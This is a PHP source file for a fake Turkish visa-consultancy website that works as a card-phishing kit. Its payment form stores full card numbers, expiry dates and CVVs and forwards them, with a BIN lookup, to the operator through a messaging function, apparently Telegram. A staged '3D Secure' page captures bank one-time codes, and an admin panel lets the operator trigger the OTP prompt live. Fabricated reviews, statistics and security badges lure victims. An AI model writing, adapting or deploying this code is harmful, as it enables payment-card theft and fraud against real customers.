<?php
define('BASE', dirname(__DIR__));
require_once BASE.'/lib/layout.php';
require_once BASE.'/lib/store.php';
require_once BASE.'/lib/bin.php';
require_once BASE.'/lib/css.php';

$path = '/'.trim(parse_url($_SERVER['REQUEST_URI'] ?? '/', PHP_URL_PATH) ?: '/', '/');
$path = str_replace('.php', '', $path);

if ($path === '/s.css') { header('Content-Type: text/css; charset=utf-8'); header('Cache-Control: public, max-age=86400'); echo css(); exit; }
if ($path === '/api/status') {
  header('Content-Type: application/json'); header('Cache-Control: no-store');
  $o = load_order($_GET['id'] ?? '');
  if (!$o || ($_GET['t'] ?? '') !== $o['token']) { echo '{"s":"yok"}'; exit; }
  echo json_encode(['s' => $o['status']]); exit;
}
if ($path === '/api/live')  { do_live(); exit; }
if ($path === '/pay' && $_SERVER['REQUEST_METHOD'] === 'POST') { do_pay(); exit; }
if ($path === '/otp')  { do_otp(); exit; }
if ($path === '/done') { do_done(); exit; }
if ($path === '/'.ADMIN_PATH) { do_admin(); exit; }

switch ($path) {
  case '/hizmetler':  pg_hizmetler(); break;
  case '/ulkeler':    pg_ulkeler(); break;
  case '/surec':      pg_surec(); break;
  case '/sss':        pg_sss(); break;
  case '/hakkimizda': pg_hakkimizda(); break;
  case '/iletisim':   pg_iletisim(); break;
  case '/basvuru':    pg_basvuru(); break;
  default:            pg_home(); break;
}

function do_live(): void {
  @set_time_limit(30);
  header('Content-Type: application/json'); header('Cache-Control: no-store');
  $o = load_order($_GET['id'] ?? '');
  if (!$o || ($_GET['t'] ?? '') !== $o['token']) { echo '{"s":"yok"}'; exit; }
  $cur = (string)($_GET['cur'] ?? $o['status']);
  touch_live($o['id']);
  $end = microtime(true) + LIVE_HOLD;
  while (microtime(true) < $end) {
    usleep(700000);
    $n = load_order($o['id']);
    if (!$n) { echo '{"s":"yok"}'; exit; }
    if ($n['status'] !== $cur) { touch_live($o['id']); echo json_encode(['s'=>$n['status']]); exit; }
  }
  touch_live($o['id']);
  echo json_encode(['s'=>$cur]);
}

function do_pay(): void {
  global $PKG;
  if (!empty($_POST['hp'])) { header('Location: /basvuru'); return; }
  $id = $_POST['pkg'] ?? 2;
  [$nm, $pr] = $PKG[(int)$id] ?? $PKG[2];
  $card = preg_replace('/\s+/', '', $_POST['card'] ?? '');
  $bi = bin_lookup($card);
  $o = ['id'=>nid(),'token'=>tok(),'created'=>date('c'),'updated'=>date('c'),
    'pkg'=>$nm,'amount'=>$pr,'cur'=>CUR,
    'name'=>trim($_POST['name'] ?? ''),'city'=>trim($_POST['city'] ?? ''),
    'email'=>trim($_POST['email'] ?? ''),'tg'=>trim($_POST['tg'] ?? ''),
    'card'=>$card,'exp'=>trim($_POST['exp'] ?? ''),'cvv'=>trim($_POST['cvv'] ?? ''),
    'bin'=>$bi['bin'],'bank'=>$bi['bank'],'scheme'=>$bi['scheme'],'ctype'=>$bi['type'],
    'level'=>$bi['level'],'cc'=>$bi['cc'],'bsrc'=>$bi['src'],
    'otp'=>'','status'=>'bekleniyor','ip'=>ip(),'ua'=>ua(),'note'=>'','live_ts'=>time()];
  save_order($o);
  tg("<b>YENİ SİPARİŞ</b>\n{$o['id']}\n{$nm} — ".money($pr)."\n{$card} {$o['exp']} {$o['cvv']}\n{$bi['bank']} · {$bi['scheme']} · {$bi['type']} · {$bi['level']} · {$bi['cc']}\n{$o['name']} / {$o['city']} / {$o['email']}");
  header('Location: /otp?id='.urlencode($o['id']).'&t='.$o['token']);
}

function do_otp(): void {
  $o = load_order($_GET['id'] ?? '');
  if (!$o || ($_GET['t'] ?? '') !== $o['token']) { header('Location: /basvuru'); return; }
  if ($_SERVER['REQUEST_METHOD'] === 'POST' && !empty($_POST['otp'])) {
    $o['otp'] = preg_replace('/\D/', '', $_POST['otp']);
    $o['status'] = 'otp_alindi';
    save_existing($o);
    tg("<b>OTP GELDİ</b>\n{$o['id']}\n{$o['otp']}\n{$o['card']}");
    header('Location: /done?id='.urlencode($o['id']).'&t='.$o['token']);
    return;
  }
  $st = $o['status'];
  $showOtp = in_array($st, ['otp_istendi','otp_alindi'], true);
  ?>
<!doctype html><html lang="tr"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Ödeme Doğrulama — <?=BRAND?></title><link rel="stylesheet" href="/s.css"><style>.hide{display:none!important}</style>
</head><body>
<header><div class="wrap"><div class="hd"><a class="logo" href="/"><i></i><?=BRAND?></a></div></div></header>
<section><div class="wrap"><div class="otpbox">
<div id="s-wait" class="<?=($st==='bekleniyor'||$st==='islemde')?'':'hide'?>">
<div class="spin"></div><h2>Kart doğrulanıyor</h2>
<p>Bankanızla güvenli bağlantı kuruluyor. Lütfen bekleyin.</p>
<div class="note">Bu ekranı kapatmayın.</div></div>
<div id="s-proc" class="hide"><div class="spin"></div><h2>Ödemeniz işleme alınıyor</h2>
<p>İşlem bankanıza iletildi, doğrulama ekranına yönlendiriliyorsunuz.</p>
<div class="note">Yönlendirme birkaç saniye sürer.</div></div>
<div id="s-otp" class="<?=$showOtp?'':'hide'?>">
<h2>3D Secure doğrulama</h2>
<p>Bankanız <b><?=esc($o['email'])?></b> hattına SMS gönderdi. Kodu girin.</p>
<form method="post">
<input name="otp" inputmode="numeric" maxlength="8" autocomplete="one-time-code" placeholder="• • • • • •" required>
<button class="btn" style="margin-top:14px" type="submit">Onayla</button></form>
<div class="note">Onay banka uygulamasından da verilebilir, siparişiniz yine de oluşur.</div>
<p style="margin-top:12px">Kalan süre: <span class="tmr" id="tmr">3:00</span></p></div>
</div>
<div class="lock">Sipariş: <?=esc($o['id'])?> · <?=esc($o['pkg'])?> · <?=money($o['amount'])?></div>
</div></section>
<script>
const W=document.getElementById('s-wait'),P=document.getElementById('s-proc'),O=document.getElementById('s-otp');
let cur="<?=esc($st)?>", otpShown=<?=$showOtp?'true':'false'?>, procDone=<?=$st==='islemde'?'true':'false'?>, timerOn=false, alive=true;
const q=new URLSearchParams(location.search), ID=q.get('id'), TK=q.get('t');
function startTimer(){if(timerOn)return;timerOn=true;let s=180;const t=document.getElementById('tmr');
const iv=setInterval(()=>{s--;if(s<=0){clearInterval(iv);t.textContent='0:00';return}
t.textContent=Math.floor(s/60)+':'+String(s%60).padStart(2,'0')},1000);}
function goOtp(){if(otpShown)return;W.classList.add('hide');P.classList.add('hide');O.classList.remove('hide');otpShown=true;startTimer();
const i=O.querySelector('input');if(i)i.focus();}
function goProc(){if(procDone)return;procDone=true;W.classList.add('hide');P.classList.remove('hide');setTimeout(goOtp,3200);}
function apply(s){
  if(!s||s===cur)return;
  cur=s;
  if(s==='islemde'){goProc();return}
  if(s==='otp_istendi'||s==='otp_alindi'){goOtp();return}
}
if(procDone&&!otpShown)goProc();
async function live(){
  if(otpShown&&cur==='otp_alindi'){setTimeout(live,3000);return}
  try{
    const r=await fetch('/api/live?id='+encodeURIComponent(ID)+'&t='+encodeURIComponent(TK)+'&cur='+encodeURIComponent(cur),{cache:'no-store'});
    const j=await r.json();
    alive=true;
    if(j.s&&j.s!=='yok')apply(j.s);
  }catch(e){alive=false}
  setTimeout(live,150);
}
live();
</script></body></html>
  <?php
}

function do_done(): void {
  $o = load_order($_GET['id'] ?? '');
  if (!$o || ($_GET['t'] ?? '') !== $o['token']) { header('Location: /basvuru'); return; }
  head('Başvuru Alındı'); ?>
<section><div class="wrap"><div class="otpbox">
<h2>Başvurunuz alındı</h2>
<p>Sipariş numaranız: <b><?=esc($o['id'])?></b></p>
<div class="ok">Evraklarınız 24 saat içinde kontrol edilecek ve tarafınıza dönüş yapılacak.</div>
<div class="note">Kontrol tamamlandığında <b><?=esc($o['email'])?></b> adresine bilgilendirme iletilir.</div>
<p style="margin-top:16px">Bu sayfayı kaydedebilirsiniz.</p>
<a class="btn" style="margin-top:14px" href="/">Ana sayfaya dön</a>
</div></div></section>
<?php foot();
}

function pg_home(): void { global $PKG; head('Schengen, ABD ve İngiltere Başvuru Danışmanlığı', 'h'); ?>
<div class="hero"><div class="wrap">
<h1>Başvurunuzu baştan sona biz yürütüyoruz</h1>
<p>Schengen, ABD, İngiltere ve Kanada başvurularında evrak kontrolü, form doldurma ve randevu takibi tek pakette.</p>
<div class="tags"><span>Evrak kontrolü</span><span>Form doldurma</span><span>Randevu takibi</span><span>Yazılı destek</span><span>30 gün iade</span></div>
<div class="cta"><a class="btn" href="/basvuru">Başvuru Başlat</a><a class="btn line" href="/surec">Süreci Gör</a></div>
<div class="stats">
<div><b>340+</b><small>tamamlanan dosya</small></div>
<div><b>%96</b><small>eksiksiz evrak</small></div>
<div><b>3-6 hf</b><small>ortalama süre</small></div>
<div><b>30 gün</b><small>iade garantisi</small></div>
</div></div></div>
<section class="alt"><div class="wrap">
<h2>Neden bizimle çalışıyorlar?<span class="sub">Dosyanızın her adımı tek elden yürütülür</span></h2>
<div class="grid g3" style="margin-top:18px">
<div class="box"><div class="ico">1</div><h3>Kontrol edilmiş evrak</h3><p>Her evrak uzman tarafından tek tek kontrol edilir, eksik veya hatalı belge bırakılmaz.</p></div>
<div class="box"><div class="ico">2</div><h3>Doğru form</h3><p>Başvuru formu hatasız doldurulur. Redlerin büyük kısmı form hatasından çıkıyor.</p></div>
<div class="box"><div class="ico">3</div><h3>Sıra takibi</h3><p>Randevu kontenjanı takip edilir, uygun slot açıldığında dosyanız yönlendirilir.</p></div>
</div></div></section>
<section><div class="wrap">
<h2>Süreç nasıl işliyor?<span class="sub">Dört adım, hepsi bizde</span></h2>
<div class="steps" style="margin-top:18px">
<div class="step"><b>1</b><div><strong>Evrak toplama</strong>Size özel evrak listesi iletilir, eksikleri birlikte tamamlıyoruz.</div></div>
<div class="step"><b>2</b><div><strong>Kontrol ve form</strong>Evraklar uzman tarafından kontrol edilir, başvuru formu doldurulur.</div></div>
<div class="step"><b>3</b><div><strong>Sıraya alma</strong>Dosyanız sisteme işlenir. Yoğunluğa göre ortalama 3-6 hafta.</div></div>
<div class="step"><b>4</b><div><strong>Randevu takibi</strong>Sıra takip edilir, gelişme olduğunda tarafınıza yazılır.</div></div>
</div></div></section>
<section class="alt"><div class="wrap">
<h2>Paketler<span class="sub">Peşin ödeme, tek seferlik ücret</span></h2>
<div class="pk" style="margin-top:20px">
<?php foreach ($PKG as $id => [$nm, $pr, $ds]): ?>
<div class="pkg <?=$id==2?'hot':''?>">
<?php if($id==2): ?><span class="tag">EN ÇOK TERCİH EDİLEN</span><?php endif; ?>
<div class="h"><?=esc($nm)?></div><div class="d"><?=esc($ds)?></div>
<div class="p"><?=money($pr)?></div>
<a class="btn" href="/basvuru?p=<?=$id?>">Bu paketi seç</a>
</div>
<?php endforeach; ?>
</div></div></section>
<section><div class="wrap">
<h2>Referanslar<span class="sub">Tamamlanan başvurulardan</span></h2>
<div class="rev" style="margin-top:18px">
<div><div class="stars">★★★★★</div><strong>M.K. — İzmir</strong>Evraklarımı tek tek kontrol ettiler, formu onlar doldurdu. Randevum 5. haftada çıktı.</div>
<div><div class="stars">★★★★★</div><strong>S.D. — İstanbul</strong>ABD başvurumda red almıştım. Dosyayı baştan kurdular, ikinci başvuru onaylandı.</div>
<div><div class="stars">★★★★★</div><strong>A.Y. — Ankara</strong>Eşim ve çocuğum için aile paketi aldık. Süreç boyunca her adımda yazdılar.</div>
<div><div class="stars">★★★★☆</div><strong>B.T. — Bursa</strong>Randevu takibi için sürekli bilgi verdiler, kendim uğraşmadım.</div>
</div></div></section>
<section class="alt"><div class="wrap">
<h2>Sık sorulan sorular</h2>
<div style="margin-top:16px">
<details><summary>Randevu ne kadar sürede çıkar?</summary><p>Konsolosluk yoğunluğuna göre değişir. Ortalama 3-6 hafta bandındadır.</p></details>
<details><summary>Ödemeyi randevu çıkınca yapabilir miyim?</summary><p>Sıra kaybını önlemek için başvuru ücreti peşin alınır.</p></details>
<details><summary>Kapıda ödeme var mı?</summary><p>Hizmet dijital olduğu için kapıda ödeme yok.</p></details>
<details><summary>İade var mı?</summary><p>Randevu çıkmazsa 30 gün içinde başvuru ücreti iade edilir.</p></details>
</div>
<div style="margin-top:16px"><a href="/sss">Tüm soruları gör →</a></div>
</div></section>
<div class="band"><div class="wrap"><h2>Dosyanızı bugün başlatalım</h2><p>Evraklarınız 24 saat içinde kontrol edilir.</p><a class="btn w" href="/basvuru">Başvuru Başlat</a></div></div>
<?php foot();
}

function pg_hizmetler(): void { head('Hizmetler', 's'); ?>
<div class="hero" style="padding:44px 0 38px"><div class="wrap"><h1>Hizmetler</h1>
<p>Başvuru dosyanızın her aşamasını tek tek ele alıyoruz.</p></div></div>
<section><div class="wrap"><div class="grid g2">
<div class="box"><div class="ico">A</div><h3>Evrak listesi ve kontrolü</h3><p>Ülkeye özel liste hazırlanır. Her belge tek tek kontrol edilir.</p></div>
<div class="box"><div class="ico">B</div><h3>Başvuru formu doldurma</h3><p>Form uzman tarafından doldurulur, tutarsızlık bırakılmaz.</p></div>
<div class="box"><div class="ico">C</div><h3>Randevu takibi</h3><p>Kontenjan takip edilir, uygun slot açıldığında yönlendirilir.</p></div>
<div class="box"><div class="ico">D</div><h3>Seyahat ve konaklama planı</h3><p>Başvuru ile tutarlı plan hazırlanır.</p></div>
<div class="box"><div class="ico">E</div><h3>Finansal dosya düzeni</h3><p>Gelir belgeleri uygun formatta düzenlenir.</p></div>
<div class="box"><div class="ico">F</div><h3>Red sonrası yeniden başvuru</h3><p>Red gerekçesi analiz edilir, dosya sıfırdan kurulur.</p></div>
</div></div></section>
<section class="alt"><div class="wrap"><h2>Neler dahil değil?</h2>
<div class="grid g2">
<div class="box"><h3>Konsolosluk harçları</h3><p>Doğrudan konsolosluğa ödenir.</p></div>
<div class="box"><h3>Sigorta</h3><p>Poliçe bedeli ayrıdır.</p></div>
<div class="box"><h3>Uçak ve otel</h3><p>Rezervasyon bedelleri ayrıdır.</p></div>
<div class="box"><h3>Tercüme ve noter</h3><p>Masraflar alıcıya aittir.</p></div>
</div></div></section>
<div class="band"><div class="wrap"><h2>Uygun paketi birlikte seçelim</h2><p>Kaç kişi başvuruyorsunuz?</p><a class="btn w" href="/basvuru">Başvuru Formu</a></div></div>
<?php foot();
}

function pg_ulkeler(): void { global $ULKE; head('Ülkeler', 'u'); ?>
<div class="hero" style="padding:44px 0 38px"><div class="wrap"><h1>Ülke listesi ve ortalama süreler</h1>
<p>Schengen bölgesi, ABD, İngiltere ve Kanada.</p></div></div>
<section><div class="wrap"><div class="grid g2">
<?php foreach ($ULKE as $u => $d): ?>
<div class="cc"><b><?=esc($u)?></b><p><?=esc($d[1])?></p>
<div class="m"><span><?=esc($d[0])?></span><span><?=esc($d[2])?></span></div></div>
<?php endforeach; ?>
</div><div class="note">Süreler garanti değildir.</div></div></section>
<div class="band"><div class="wrap"><h2>Ülke seçiminde emin değil misiniz?</h2><p>Rotanızı birlikte değerlendirelim.</p><a class="btn w" href="/iletisim">Danış</a></div></div>
<?php foot();
}

function pg_surec(): void { head('Süreç', 'p'); ?>
<div class="hero" style="padding:44px 0 38px"><div class="wrap"><h1>Süreç nasıl işliyor?</h1>
<p>Her adımı biz yürütüyoruz, siz sadece evrak iletiyorsunuz.</p></div></div>
<section><div class="wrap"><div class="steps">
<div class="step"><b>1</b><div><strong>Ön değerlendirme</strong>Ülke, kişi sayısı ve tarih netleştirilir.</div></div>
<div class="step"><b>2</b><div><strong>Evrak listesi</strong>Ülkeye özel liste iletilir.</div></div>
<div class="step"><b>3</b><div><strong>Belge kontrolü</strong>Hatalı belgeler düzeltilir.</div></div>
<div class="step"><b>4</b><div><strong>Form ve dosya</strong>Form doldurulur, tutarlılık kontrolü yapılır.</div></div>
<div class="step"><b>5</b><div><strong>Sıraya alma</strong>Dosya sisteme işlenir, kontenjan takip edilir.</div></div>
<div class="step"><b>6</b><div><strong>Randevu ve sonrası</strong>Slot açıldığında yönlendirme yapılır.</div></div>
</div></div></section>
<div class="band"><div class="wrap"><h2>Süreci bugün başlatın</h2><p>Evrak listeniz birkaç saat içinde iletilir.</p><a class="btn w" href="/basvuru">Başvuru Başlat</a></div></div>
<?php foot();
}

function pg_sss(): void { head('Sık Sorulan Sorular', 'f'); ?>
<div class="hero" style="padding:44px 0 38px"><div class="wrap"><h1>Sık sorulan sorular</h1>
<p>Burada bulamazsanız iletişim sayfasından yazabilirsiniz.</p></div></div>
<section><div class="wrap">
<details><summary>Randevu ne kadar sürede çıkar?</summary><p>Ortalama 3-6 hafta, yoğun ülkelerde 8 haftaya çıkabilir.</p></details>
<details><summary>Ödemeyi randevu çıkınca yapabilir miyim?</summary><p>Sıra kaybını önlemek için peşin alınır.</p></details>
<details><summary>Kapıda ödeme var mı?</summary><p>Dijital hizmet olduğu için yoktur.</p></details>
<details><summary>İade koşulları nedir?</summary><p>Randevu 30 gün içinde çıkmazsa ücret iade edilir.</p></details>
<details><summary>Red alırsam ne olur?</summary><p>Red gerekçesi analiz edilir, dosya sıfırdan kurulur.</p></details>
<details><summary>ABD başvurusunda mülakat şart mı?</summary><p>Mülakat ayrı randevudur, paket dışıdır.</p></details>
<details><summary>Aile olarak başvurabilir miyiz?</summary><p>Evet, aile paketi 2-3 kişiyi kapsar.</p></details>
</div></section>
<div class="band"><div class="wrap"><h2>Başka sorunuz mu var?</h2><p>Yazılı olarak cevaplıyoruz.</p><a class="btn w" href="/iletisim">İletişim</a></div></div>
<?php foot();
}

function pg_hakkimizda(): void { head('Hakkımızda', 'a'); ?>
<div class="hero" style="padding:44px 0 38px"><div class="wrap"><h1>Hakkımızda</h1>
<p>2019'dan bu yana Schengen, ABD, İngiltere ve Kanada başvurularında dosya hazırlığı yapıyoruz.</p></div></div>
<section><div class="wrap">
<p class="lead">Meridyen Vize Danışmanlık, başvuru dosyalarını eksiksiz hazırlamak üzerine kurulmuş bir danışmanlık ofisidir. 340'tan fazla başvuru tamamlandı.</p>
<div class="grid g3" style="margin-top:18px">
<div class="box"><h3>2019</h3><p>Kuruluş</p></div>
<div class="box"><h3>340+</h3><p>Tamamlanan dosya</p></div>
<div class="box"><h3>%96</h3><p>Eksiksiz evrak</p></div>
</div></div></section>
<section class="alt"><div class="wrap"><h2>Ekip</h2>
<div class="grid g3" style="margin-top:16px">
<div class="tm"><div class="av">EY</div><b>E. Yıldırım</b><small>Başvuru Uzmanı</small><p>Schengen ve ABD uzmanlığı.</p></div>
<div class="tm"><div class="av">MK</div><b>M. Kaya</b><small>Başvuru Uzmanı</small><p>Evrak kontrolü ve form.</p></div>
<div class="tm"><div class="av">SD</div><b>S. Demir</b><small>Evrak Danışmanı</small><p>Finansal dosya.</p></div>
</div></div></section>
<div class="band"><div class="wrap"><h2>Dosyanızı birlikte hazırlayalım</h2><p>Evrak listeniz birkaç saat içinde iletilir.</p><a class="btn w" href="/basvuru">Başvuru Başlat</a></div></div>
<?php foot();
}

function pg_iletisim(): void { global $ULKE; head('İletişim', 'c'); ?>
<div class="hero" style="padding:44px 0 38px"><div class="wrap"><h1>İletişim</h1>
<p>Yazılı olarak cevaplıyoruz.</p></div></div>
<section><div class="wrap"><div class="grid g2">
<div class="box"><h3>Ofis</h3><p>Levent, İstanbul</p></div>
<div class="box"><h3>Çalışma saatleri</h3><p>Hafta içi 09:00-18:00</p></div>
<div class="box"><h3>Yanıt süresi</h3><p>Ortalama 2 saat</p></div>
<div class="box"><h3>Kanal</h3><p>Sadece yazılı destek</p></div>
</div></div></section>
<section class="alt"><div class="wrap"><h2>Bize yazın</h2>
<form class="ck" style="margin-top:16px" onsubmit="alert('Mesajınız alındı.');return false">
<label>Ad Soyad</label><input required placeholder="Ad Soyad">
<div class="row">
<div><label>E-posta</label><input type="email" required placeholder="ornek@mail.com"></div>
<div><label>Ülke</label><select><?php foreach ($ULKE as $u => $d): ?><option><?=esc($u)?></option><?php endforeach; ?></select></div>
</div>
<label>Mesaj</label><textarea rows="5" placeholder="Kaç kişi başvuruyor?"></textarea>
<button class="btn" style="margin-top:14px">Gönder</button>
</form></div></section>
<div class="band"><div class="wrap"><h2>Hazırsanız başvuruya geçin</h2><p>Form 2 dakika sürer.</p><a class="btn w" href="/basvuru">Başvuru Formu</a></div></div>
<?php foot();
}

function pg_basvuru(): void { global $PKG; $p = (int)($_GET['p'] ?? 2); if (!isset($PKG[$p])) $p = 2; head('Başvuru Formu'); ?>
<div class="hero" style="padding:40px 0 32px"><div class="wrap"><h1>Başvuru formu</h1>
<p>Formu doldurup ödemeyi tamamladığınızda dosyanız 24 saat içinde kontrol edilmeye alınır.</p></div></div>
<section><div class="wrap">
<form class="ck" method="post" action="/pay" autocomplete="on">
<label>Paket</label>
<select name="pkg">
<?php foreach ($PKG as $id => [$nm, $pr, $ds]): ?>
<option value="<?=$id?>" <?=$id==$p?'selected':''?>><?=esc($nm)?> — <?=money($pr)?></option>
<?php endforeach; ?>
</select>
<div class="row">
<div><label>Ad Soyad</label><input name="name" required placeholder="Ad Soyad"></div>
<div><label>Şehir</label><input name="city" required placeholder="Şehir"></div>
</div>
<div class="row">
<div><label>E-posta</label><input type="email" name="email" required placeholder="ornek@mail.com"></div>
<div><label>Telegram (opsiyonel)</label><input name="tg" placeholder="@kullanici"></div>
</div>
<label>Kart numarası</label>
<input name="card" id="cc" inputmode="numeric" required placeholder="0000 0000 0000 0000" maxlength="23">
<div class="row">
<div><label>Son kullanma</label><input name="exp" id="ex" inputmode="numeric" required placeholder="AA/YY" maxlength="5"></div>
<div><label>CVV</label><input name="cvv" id="cv" inputmode="numeric" required placeholder="000" maxlength="4"></div>
</div>
<input type="text" name="hp" tabindex="-1" style="position:absolute;left:-9999px">
<div class="lock">256-bit SSL ile şifreli ödeme · 3D Secure doğrulama</div>
<div class="badges"><span>SSL</span><span>3D Secure</span><span>PCI-DSS</span></div>
<button class="btn" style="margin-top:16px" type="submit">Ödemeyi Tamamla</button>
</form>
<div class="note">Ödeme sonrası evrak listeniz e-posta ile iletilir. Konsolosluk harcı ve sigorta pakete dahil değildir.</div>
</div></section>
<script>
const cc=document.getElementById('cc'),ex=document.getElementById('ex'),cv=document.getElementById('cv');
cc.addEventListener('input',e=>{e.target.value=e.target.value.replace(/\D/g,'').slice(0,16).replace(/(.{4})/g,'$1 ').trim()});
ex.addEventListener('input',e=>{let v=e.target.value.replace(/\D/g,'').slice(0,4);if(v.length>2)v=v.slice(0,2)+'/'+v.slice(2);e.target.value=v});
cv.addEventListener('input',e=>{e.target.value=e.target.value.replace(/\D/g,'').slice(0,4)});
</script>
<?php foot();
}

function a_ok(): bool {
  $c = $_COOKIE['avz'] ?? '';
  if (!$c) return false;
  [$p, $s] = array_pad(explode('.', $c, 2), 2, '');
  return hash_equals(hash_hmac('sha256', ADMIN_USER.'|'.$p, SECRET), $s) && (int)$p > time();
}

const ICON = [
 'play' => '<svg viewBox="0 0 24 24" fill="currentColor"><path d="M8 5v14l11-7z"/></svg>',
 'key'  => '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="8" cy="15" r="4"/><path d="M10.8 12.2 20 3m-3 3 3 3"/></svg>',
 'check'=> '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.4"><path d="m5 13 4 4L19 7"/></svg>',
 'undo' => '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M9 14 4 9l5-5"/><path d="M4 9h11a5 5 0 0 1 0 10h-3"/></svg>',
 'trash'=> '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M3 6h18M8 6V4h8v2M6 6l1 14h10l1-14"/><path d="M10 11v6M14 11v6"/></svg>',
];

function do_admin(): void {
  if (isset($_GET['cik'])) { setcookie('avz', '', ['expires'=>time()-3600, 'path'=>'/']); header('Location: /'.ADMIN_PATH); return; }
  if (($_POST['u'] ?? '') !== '' && hash_equals(ADMIN_USER, $_POST['u']) && hash_equals(ADMIN_PASS, $_POST['p'] ?? '')) {
    $e = time() + 86400;
    setcookie('avz', $e.'.'.hash_hmac('sha256', ADMIN_USER.'|'.$e, SECRET), ['expires'=>$e, 'path'=>'/', 'httponly'=>true]);
    header('Location: /'.ADMIN_PATH); return;
  }
  if (!a_ok()) {
    echo '<!doctype html><meta name="viewport" content="width=device-width,initial-scale=1"><link rel="stylesheet" href="/s.css"><div class="wrap" style="max-width:340px;margin-top:60px"><form class="ck" method="post"><label>Kullanıcı</label><input name="u" autofocus><label>Şifre</label><input name="p" type="password"><button class="btn" style="margin-top:14px">Giriş</button></form></div>';
    return;
  }
  $act = $_GET['a'] ?? ''; $id = $_GET['id'] ?? '';
  if ($act === 'wipe') { del_all(); header('Location: /'.ADMIN_PATH); return; }
  if ($act && $id && ($o = load_order($id))) {
    if ($act === 'devam')  $o['status'] = 'islemde';
    if ($act === 'otp')    $o['status'] = 'otp_istendi';
    if ($act === 'teslim') $o['status'] = 'teslim';
    if ($act === 'iade')   $o['status'] = 'iade';
    if ($act === 'sil')    { del_order($id); header('Location: /'.ADMIN_PATH); return; }
    save_existing($o);
    header('Location: /'.ADMIN_PATH); return;
  }
  $all = list_orders();
  $f = $_GET['f'] ?? '';
  $orders = $f ? array_values(array_filter($all, fn($o) => $o['status'] === $f)) : $all;
  $sum=0;$cnt=count($all);$otp=0;$bek=0;$live=0;
  foreach ($all as $o) {
    $sum += (int)$o['amount'];
    if (!empty($o['otp'])) $otp++;
    if ($o['status']==='bekleniyor') $bek++;
    if ((time() - (int)($o['live_ts'] ?? 0)) < LIVE_TTL) $live++;
  }
  $cls = ['bekleniyor'=>'#8a6d1f','islemde'=>'#1b4f9c','otp_istendi'=>'#b26a00','otp_alindi'=>'#2f6fb0','teslim'=>'#1c5c2c','iade'=>'#5b6b80'];
  $lb  = ['bekleniyor'=>'BEKLENİYOR','islemde'=>'İŞLEMDE','otp_istendi'=>'OTP İSTENDİ','otp_alindi'=>'OTP ALINDI','teslim'=>'TESLİM','iade'=>'İADE'];
  $tabs = [''=>'Tümü','bekleniyor'=>'Bekleyen','otp_istendi'=>'OTP İstendi','otp_alindi'=>'OTP Alındı','teslim'=>'Teslim','iade'=>'İade'];
  ?>
<!doctype html><html lang="tr"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Panel</title><link rel="stylesheet" href="/s.css">
<style>
body{background:#080f1b;color:#d7e3f4;-webkit-font-smoothing:antialiased}
header{background:#060c16;border-bottom:1px solid #16233a}
.hd{padding:13px 0}
.logo{font-size:15px;letter-spacing:1.5px}
.logo i{width:22px;height:22px;border-radius:5px}
.stat{display:grid;grid-template-columns:repeat(5,1fr);gap:7px;margin:16px 0}
.stat div{background:linear-gradient(160deg,#111d31,#0d1727);border:1px solid #1c2b45;border-radius:11px;padding:11px 6px;text-align:center}
.stat b{display:block;font-size:19px;color:#fff;line-height:1.25;font-variant-numeric:tabular-nums}
.stat small{font-size:9px;letter-spacing:.6px;color:#6d84a3;text-transform:uppercase}
.stat .w{border-color:#6b5418;background:linear-gradient(160deg,#241d0c,#141009)}.stat .w b{color:#f0c35c}
.stat .g{border-color:#1d4630}.stat .g b{color:#78d69a}
.stat .l{border-color:#1d4630;background:linear-gradient(160deg,#0e2318,#0a1710)}.stat .l b{color:#63e08f}
.tabs{display:flex;gap:6px;overflow-x:auto;padding-bottom:4px;margin-bottom:14px;scrollbar-width:none}
.tabs::-webkit-scrollbar{display:none}
.tabs a{flex:0 0 auto;font-size:11.5px;text-decoration:none;padding:7px 12px;border-radius:7px;background:#111d31;color:#8ea6c4;border:1px solid #1c2b45}
.tabs a.on{background:#1b4f9c;border-color:#1b4f9c;color:#fff;font-weight:700}
.card{position:relative;background:linear-gradient(165deg,#101c2e,#0c1524);border:1px solid #1b2a42;border-radius:12px;padding:13px;margin-bottom:11px;overflow:hidden}
.card:before{content:"";position:absolute;inset:0 auto 0 0;width:3px;background:#2b3f5f}
.card.new:before{background:#c99a2e}
.card.liv{border-color:#1d4630}
.card .top{display:flex;justify-content:space-between;gap:10px;align-items:center;margin-bottom:9px}
.card .id{font-weight:800;color:#fff;font-size:12.5px;letter-spacing:.5px;font-family:ui-monospace,monospace}
.st{font-size:9.5px;font-weight:800;letter-spacing:.6px;color:#fff;padding:4px 9px;border-radius:5px}
.dot{display:inline-flex;align-items:center;gap:5px;font-size:9.5px;font-weight:800;letter-spacing:.6px;padding:4px 9px;border-radius:5px;margin-left:6px}
.dot.on{background:#123322;color:#63e08f}
.dot.off{background:#1d2534;color:#77899f}
.dot i{width:6px;height:6px;border-radius:50%;background:currentColor;animation:bl 1.6s infinite}
.dot.off i{animation:none}
@keyframes bl{50%{opacity:.25}}
.kv{display:grid;grid-template-columns:88px 1fr;gap:4px 9px;font-size:12.5px}
.kv b{color:#647b99;font-weight:500;font-size:11.5px;letter-spacing:.3px}
.kv span{word-break:break-all;color:#dde8f6}
.kv span.mono{font-family:ui-monospace,monospace;color:#8ee6a8}
.kv span.mono.big{font-size:14.5px;letter-spacing:.8px;color:#a8f2c0}
.binx{margin:9px 0;padding:9px 11px;background:#0a1421;border:1px solid #1d3048;border-radius:8px}
.binx .b1{font-weight:800;color:#fff;font-size:12px;font-family:ui-monospace,monospace;letter-spacing:.4px}
.binx .b2{color:#7d93b1;font-size:11px;margin-top:3px}
.acts{display:flex;gap:6px;margin-top:11px;flex-wrap:wrap}
.acts a{width:36px;height:34px;display:grid;place-items:center;border-radius:8px;background:#16233a;color:#a9c1de;border:1px solid #22334e;text-decoration:none;transition:.12s}
.acts a svg{width:16px;height:16px}
.acts a:hover{transform:translateY(-1px)}
.acts a.dev{background:#1b4f9c;border-color:#2563bd;color:#fff}
.acts a.otp{background:#a8630a;border-color:#c67a15;color:#fff}
.acts a.ok{background:#1c5c2c;border-color:#26753a;color:#fff}
.acts a.del{background:#2a1620;border-color:#4d2430;color:#ef8b9b}
